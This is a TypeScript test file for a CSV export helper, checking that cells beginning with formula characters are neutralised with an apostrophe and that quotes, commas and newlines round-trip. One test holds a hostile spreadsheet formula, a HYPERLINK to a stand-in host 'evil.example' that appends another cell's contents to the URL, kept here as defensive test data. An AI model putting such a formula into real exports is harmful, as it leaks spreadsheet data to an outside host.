import test from 'node:test';
import assert from 'node:assert/strict';
import { csvCell } from './export';

/** A small RFC 4180 reader, enough to prove a written row reads back intact. */
function parseCsvRow(line: string): string[] {
  const cells: string[] = [];
  let i = 0;
  while (i < line.length) {
    assert.equal(line[i], '"', 'every cell is quoted');
    let value = '';
    i++;
    for (;;) {
      if (line[i] === '"' && line[i + 1] === '"') {
        value += '"';
        i += 2;
      } else if (line[i] === '"') {
        i++;
        break;
      } else {
        value += line[i++];
      }
    }
    cells.push(value);
    if (line[i] === ',') i++;
  }
  return cells;
}

test('a leading formula character is neutralised with an apostrophe (T7)', () => {
  assert.equal(csvCell('=HYPERLINK(1)'), `"'=HYPERLINK(1)"`);
  for (const lead of ['=', '+', '-', '@', '\t', '\r']) {
    assert.ok(csvCell(`${lead}cmd`).startsWith(`"'${lead}`), JSON.stringify(lead));
  }
});

test('a hostile page title cannot become a live spreadsheet formula', () => {
  const title = '=HYPERLINK("https://evil.example/?d="&A2,"Open")';
  const [cell] = parseCsvRow(csvCell(title));
  assert.equal(cell, `'${title}`);
});

test('commas, quotes and newlines survive a round trip', () => {
  const values = ['plain', 'with, comma', 'with "quotes"', 'two\nlines', ''];
  assert.deepEqual(parseCsvRow(values.map(csvCell).join(',')), values);
});

test('ordinary text and numbers are left alone', () => {
  assert.equal(csvCell('Page Title'), '"Page Title"');
  assert.equal(csvCell(87), '"87"');
  assert.equal(csvCell(undefined), '""');
  assert.equal(csvCell(null), '""');
});
